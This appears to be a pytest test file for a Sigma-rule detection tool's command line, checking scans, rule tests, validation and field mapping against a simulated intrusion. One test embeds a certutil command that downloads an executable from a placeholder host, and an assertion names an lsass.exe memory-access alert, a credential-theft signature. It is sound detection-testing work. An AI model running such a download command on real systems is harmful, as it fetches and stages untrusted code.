import json
from pathlib import Path

import pytest

from sigmahunt.cli import main

ROOT = Path(__file__).resolve().parent.parent
RULES = str(ROOT / "rules")
EVENTS = str(ROOT / "samples" / "events.jsonl")


def run(capsys, *argv):
    code = main(list(argv))
    out, err = capsys.readouterr()
    return code, out, err


def test_scan_sample_attack_chain_end_to_end(capsys, tmp_path):
    out_file = tmp_path / "alerts.json"
    code, out, _ = run(capsys, "scan", "-r", RULES, "-e", EVENTS, "--json", "-o", str(out_file))
    assert code == 0
    report = json.loads(out)
    assert report == json.loads(out_file.read_text())
    titles = {a["rule_title"] for a in report["alerts"]}
    # every rule in the pack fires on the simulated intrusion...
    assert len(titles) == 9
    # ...and none of the benign look-alike events produce an alert
    flagged = {a["event_index"] for a in report["alerts"]}
    benign = [i for i, line in enumerate(Path(EVENTS).read_text().splitlines())
              if any(s in line for s in ("chrome.exe", "mmc.exe", "/query", "10.20.30.40", "manage.py", "MsMpEng", "-NonInteractive"))]
    assert benign and not flagged & set(benign)
    assert report["summary"]["highest_level"] == "critical"


def test_scan_fail_on_and_min_level(capsys):
    assert run(capsys, "scan", "-r", RULES, "-e", EVENTS, "--fail-on", "critical")[0] == 1
    code, out, _ = run(capsys, "scan", "-r", RULES, "-e", EVENTS, "--min-level", "critical", "--json")
    assert code == 0
    assert {a["level"] for a in json.loads(out)["alerts"]} == {"critical"}


def test_scan_human_output(capsys):
    code, out, _ = run(capsys, "scan", "-r", RULES, "-e", EVENTS)
    assert "[CRIT]" in out and "lsass.exe (access 0x1010)" in out and "By rule:" in out


def test_test_command(capsys):
    code, out, _ = run(capsys, "test", "-r", RULES, "-t", str(ROOT / "rule_tests"), "--require-tests")
    assert code == 0 and "cases passed" in out


def test_test_command_require_tests_fails_on_gap(capsys, tmp_path):
    only_one = tmp_path / "one.yml"
    only_one.write_text((ROOT / "rule_tests" / "certutil_download.yml").read_text())
    assert run(capsys, "test", "-r", RULES, "-t", str(only_one))[0] == 0
    code, out, _ = run(capsys, "test", "-r", RULES, "-t", str(only_one), "--require-tests")
    assert code == 1 and "rules with no tests" in out


def test_validate_and_coverage(capsys):
    code, out, _ = run(capsys, "validate", "-r", RULES)
    assert code == 0 and "9 rule(s) valid" in out
    code, out, _ = run(capsys, "coverage", "-r", RULES, "--json")
    assert code == 0 and json.loads(out)["rules"] == 9


def test_invalid_rule_exits_2(capsys, tmp_path):
    bad = tmp_path / "bad.yml"
    bad.write_text("title: x\nlogsource: {product: p}\ndetection: {sel: {A: 1}, condition: nope}\n")
    code, _, err = run(capsys, "validate", "-r", str(bad))
    assert code == 2 and "undefined search identifier" in err


def test_field_map_flag_runs_rules_over_ecs_events(capsys, tmp_path):
    ecs = tmp_path / "ecs.jsonl"
    ecs.write_text(json.dumps({
        "logsource": {"product": "windows", "category": "process_creation"},
        "process": {"executable": "C:\\Windows\\System32\\certutil.exe",
                    "command_line": "certutil -urlcache -f http://203.0.113.5/x.exe x.exe"},
    }) + "\n")
    code, out, _ = run(capsys, "scan", "-r", RULES, "-e", str(ecs), "--field-map", str(ROOT / "mappings" / "ecs.yml"), "--json")
    assert [a["rule_id"] for a in json.loads(out)["alerts"]] == ["f8ebcf24-49c2-443c-9868-d71efd82c451"]


def test_missing_subcommand_is_usage_error():
    with pytest.raises(SystemExit):
        main([])
